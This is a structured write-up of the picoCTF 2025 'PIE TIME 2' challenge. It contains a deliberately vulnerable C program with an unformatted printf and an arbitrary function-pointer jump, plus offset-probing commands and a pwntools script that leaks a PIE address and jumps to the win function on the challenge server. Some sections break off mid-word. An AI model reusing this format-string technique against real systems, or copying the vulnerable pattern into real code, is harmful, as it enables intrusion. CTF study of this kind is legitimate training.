# PIE TIME 2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E4B6DDD19A046151`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2025/Binary_Exploitation/PIE_TIME_2.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2025/Binary_Exploitation/PIE_TIME_2.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** picoCTF
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/491

## Concept

Challenge link: https://learn.cylabacademy.org/library/491

## Objective

Reproduce the documented solution for PIE TIME 2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Analyse the C file
- Analyse the binary
- Find the format string offset

## Tools

netcat, python, pwntools, gdb, checksec, strings, file

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/491

**Expected:** Level: Medium
Points: 200
Tags: Binary Exploitation, picoCTF 2025, browser_webshell_solvable
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: Darkraicg492

Description:
Can you try to get the flag? I'm not revealing anything anymore!!

Connect to the program with netcat:

$ nc rescued-float.picoctf.net 54616 

The program's source code can be downloaded here. 
The binary can be downloaded here.
 
Hints:
1. What vulnerability can be exploited to leak the address?
2. Please be mindful of the size of pointers in this binary

### analysis: Analyse the C file

We start by analysing the C source code. In summary we have: The main function sets up a signal handler, make sure stdout is unbuffered and calls the call_functions function In call_functions we read data to a buffer with fgets and prints the buffer with printf but without a format specifier. We also get a change to input an address of a function we want to call and this function is then called. The win function is of course the function we want to call. It prints the flag for us.

```c
#include 
#include 
#include 
#include 

void segfault_handler() {
  printf("Segfault Occurred, incorrect address.\n");
  exit(0);
}

void call_functions() {
  char buffer[64];
  printf("Enter your name:");
  fgets(buffer, 64, stdin);
  printf(buffer);

  unsigned long val;
  printf(" enter the address to jump to, ex => 0x12345: ");
  scanf("%lx", &val);

  void (*foo)(void) = (void (*)())val;
  foo();
}

int win() {
  FILE *fptr;
  char c;

  printf("You won!\n");
  // Open file
  fptr = fopen("flag.txt", "r");
  if (fptr == NULL)
  {
      printf("Cannot open file.\n");
      exit(0);
  }

  // Read contents from file
  c = fgetc(fptr);
  while (c != EOF)
  {
      printf ("%c", c);
      c = fgetc(fptr);
  }

  printf("\n");
  fclose(fptr);
}

int main() {
  signal(SIGSEGV, segfault_handler);
  setvbuf(stdout, NULL, _IONBF, 0); // _IONBF = Unbuffered

  call_functions();
  return 0;
}
```

### analysis: Analyse the binary

Next, we analyse the binary As in the previous challenge the binary is 64-bit ELF file and a Position-Independent Executable.

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2025/Binary_Exploitation/PIE_TIME_2]
└─$ file vuln 
vuln: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=89c0ed5ed3766d1b85809c2bef48b6f5f0ef9364, for GNU/Linux 3.2.0, not stripped

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2025/Binary_Exploitation/PIE_TIME_2]
└─$ pwn checksec vuln                                       
[*] '/mnt/hgfs/CTFs/picoCTF/picoCTF_2025/Binary_Exploitation/PIE_TIME_2/vuln'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2025/Binary_Exploitation/PIE_TIME_2]
└─$ checksec --file=vuln           
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified       Fortifiable     FILE
Full RE

### analysis: Find the format string offset

We can't use absolute addresses directly but we can use relative offsets between two known addresses. If we then know (leak) the absolute address of one known address, we can then calculate the absolute address of the other. We will use the %p (pointer) format string specifier to leak the address. With the syntax %X$p we can leak the pointer at offset X. This nifty python code will help us find a good candidate for the offset. We will use it with gdb to hunt for a good offset. Not a perfect matc

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2025/Binary_Exploitation/PIE_TIME_2]
└─$ python -c "print('|'.join(['%d:%%%d\$p' % (i,i) for i in range(1,20)]))"
1:%1$p|2:%2$p|3:%3$p|4:%4$p|5:%5$p|6:%6$p|7:%7$p|8:%8$p|9:%9$p|10:%10$p|11:%11$p|12:%12$p|13:%13$p|14:%14$p|15:%15$p|16:%16$p|17:%17$p|18:%18$p|19:%19$p
```

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2025/Binary_Exploitation/PIE_TIME_2]
└─$ gdb -q ./vuln                                                                          
Reading symbols from ./vuln...
(No debugging symbols found in ./vuln)
(gdb) r  0x12345: 
Program received signal SIGSEGV, Segmentation fault.
0x00007ffff7e14030 in _IO_file_jumps () from /usr/lib/x86_64-linux-gnu/libc.so.6
(gdb) info functio

### exploitation: Write a solve script

Then we write a solve script in Python with the help of pwntools. Install with sudo apt install python3-pwntools if needed.

```python
#!/usr/bin/python

from pwn import *

SERVER = 'rescued-float.picoctf.net'
PORT = 54616

FMT_OFFSET = 19
ADDR_OFFSET = 0xd7

exe = context.binary = ELF('./vuln', checksec=False)

# Set output level (critical, error, warning, info, debug)
context.log_level = "info"

# Connect to server
io = remote(SERVER, PORT)  

# Send format string to leak address
io.sendlineafter(b"Enter your name:", f"%{FMT_OFFSET}$p".encode())
leak_addr = int(io.recvlineS(drop=True)[2:],16)
print(f"Leak addr: {hex(leak_addr)}")

# Calculate the address of win and send it
win_addr = leak_addr - ADDR_OFFSET
print(f"Win addr:  {hex(win_addr)}")
io.sendline(str(hex(win_addr)).encode())

# Get the flag and print it
won = io.recvline()
flag = io.recvlineS()
print(f"Flag: {flag}")
io.close()
```

### flag_recovery: Get the flag

Finally, we run the script and get the flag For additional information, please see the references below.

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2025/Binary_Exploitation/PIE_TIME_2]
└─$ ./solve.py
[+] Opening connection to rescued-float.picoctf.net on port 54616: Done
Leak addr: 0x5d0462817441
Win addr:  0x5d046281736a
Flag: <REDACTED_FLAG>

[*] Closed connection to rescued-float.picoctf.net port 54616

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2025/Binary_Exploitation/PIE_TIME_2.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2025/Binary_Exploitation/PIE_TIME_2.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
